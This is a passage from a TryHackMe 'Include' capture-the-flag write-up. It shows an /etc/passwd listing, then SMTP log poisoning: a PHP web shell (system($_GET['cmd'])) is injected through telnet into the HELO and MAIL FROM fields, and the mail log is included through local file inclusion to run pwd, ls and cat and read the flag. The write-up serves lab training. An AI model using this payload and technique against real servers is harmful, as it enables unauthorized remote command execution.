landscape:x:110:115::/var/lib/landscape:/usr/sbin/nologin
pollinate:x:111:1::/var/cache/pollinate:/bin/false
ec2-instance-connect:x:112:65534::/nonexistent:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
tryhackme:x:1001:1001:,,,:/home/tryhackme:/bin/bash
mysql:x:113:119:MySQL Server,,,:/nonexistent:/bin/false
postfix:x:114:121::/var/spool/postfix:/usr/sbin/nologin
dovecot:x:115:123:Dovecot mail server,,,:/usr/lib/dovecot:/usr/sbin/nologin
dovenull:x:116:124:Dovecot login user,,,:/nonexistent:/usr/sbin/nologin
joshua:x:1002:1002:,,,:/home/joshua:/bin/bash
charles:x:1003:1003:,,,:/home/charles:/bin/bash
```

Alongside the system accounts, the file listed `joshua` and `charles`. I kept those usernames for the mail-service investigation.

### Looking for a mail log

Because SMTP was available, I considered whether a mail log could connect the file inclusion to command execution. I looked up the mail-log location and tried `/var/log/mail.log`.

![Mail-log location lookup captured during the solve](<../../assets/writeups/thm-include/Pasted image 20261115024612.png>)

The request returned HTTP 200 with an empty body. At that point, the response alone did not tell me whether the log was empty or whether I had reached the right file. I needed to generate some mail activity and check again.

![Initial mail-log request with an empty response and the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115024844.png>)

## 6. SMTP log poisoning

### Sending a normal message first

I connected to SMTP and sent a test message to `charles`, one of the users found in `/etc/passwd`. The transcript also records my initial syntax error before the server accepted the sender address.

```text
──(kali㉿kali)-[~/Desktop/thm]
└─$ telnet 10.48.154.139 25
Trying 10.48.154.139...
Connected to 10.48.154.139.
Escape character is '^]'.
220 mail.filepath.lab ESMTP Postfix (Ubuntu)
HELO valak.com
250 mail.filepath.lab
MAIL FROM valak@valak.com
501 5.5.4 Syntax: MAIL FROM:<address>
^[[A^[[B
502 5.5.2 Error: command not recognized
MAIL FROM:valak@valak.com
250 2.1.0 Ok
RCPT TO:charles
250 2.1.5 Ok
DATA
354 End data with <CR><LF>.<CR><LF>
Subject: Hello

Hey,

This is a test email sent using SMTP.

Regards,
Attacker
.
250 2.0.0 Ok: queued as 59AF5FF8B6
```

Afterward, the file-inclusion response showed entries for the SMTP connection and message delivery. The body of the message was not present in the captured log output, so putting PHP only in the message body would not put it in the log I was reading.

![Mail-log entries after sending a normal message, with the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115025816.png>)

### Injecting PHP through SMTP fields

I used a short PHP payload that passed the `cmd` query parameter to `system()`:

```php
<?php system($_GET['cmd']);?>
```

In the next SMTP attempt, I put the PHP into both the `HELO` value and the sender address:

```text
┌──(kali㉿kali)-[~/Desktop/thm]
└─$ telnet 10.48.154.139 25
Trying 10.48.154.139...
Connected to 10.48.154.139.
Escape character is '^]'.
220 mail.filepath.lab ESMTP Postfix (Ubuntu)
HELO <?php system($_GET['cmd']); ?>
250 mail.filepath.lab
MAIL FROM:valak@<?php system($_GET['cmd']); ?>
250 2.1.0 Ok
RCPT TO:charles
250 2.1.5 Ok
DATA
354 End data with <CR><LF>.<CR><LF>
Subject: Hello

Hey,

This is a test email sent using SMTP.

Regards,
Attacker
.
250 2.0.0 Ok: queued as AA9DDFF8B6
```

The resulting log output showed the injected material in a sender-related entry.

![Mail-log response after the PHP injection attempt, with the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115031044.png>)

## 7. Command execution and the final flag

### Testing the cmd parameter

I requested the mail log through the existing file-inclusion endpoint and added `cmd=pwd`. The response contained `/var/www/html`, confirming command execution through the injected PHP.

![Mail-log inclusion with cmd=pwd, with the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115032436.png>)

Next, I used `cmd=ls`. The result listed the application files and a text file whose name matched the final flag's value. That filename is redacted as well as the flag itself.

![Directory listing containing the flag file, with its name and the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115032727.png>)

### Reading the flag file

I then used `cat` to read the file under `/var/www/html/`. In the screenshot, the command was supplied through the `cmd` parameter of the same mail-log inclusion request.

The command was equivalent to the following, with the flag-bearing filename replaced by a placeholder:

```text
cat /var/www/html/<REDACTED_FLAG_FILENAME>.txt
```

The response returned the final flag.

![Command output containing the final flag, with the flag, its filename, and the session cookie redacted](<../../assets/writeups/thm-include/Pasted image 20261115032856.png>)

## Conclusion

The route I used connected several application features: the recommendation form changed an authorization property, the banner-image fetch reached internal APIs, and the exposed credentials opened SysMon. Its image-loading endpoint then gave me local file inclusion.

SMTP supplied the last link. A normal message showed what the mail log recorded; moving the PHP into logged SMTP fields gave me a way to combine that log with file inclusion and execute commands. I finished by locating and reading the flag file, without taking a separate SSH, POP3, or IMAP route.
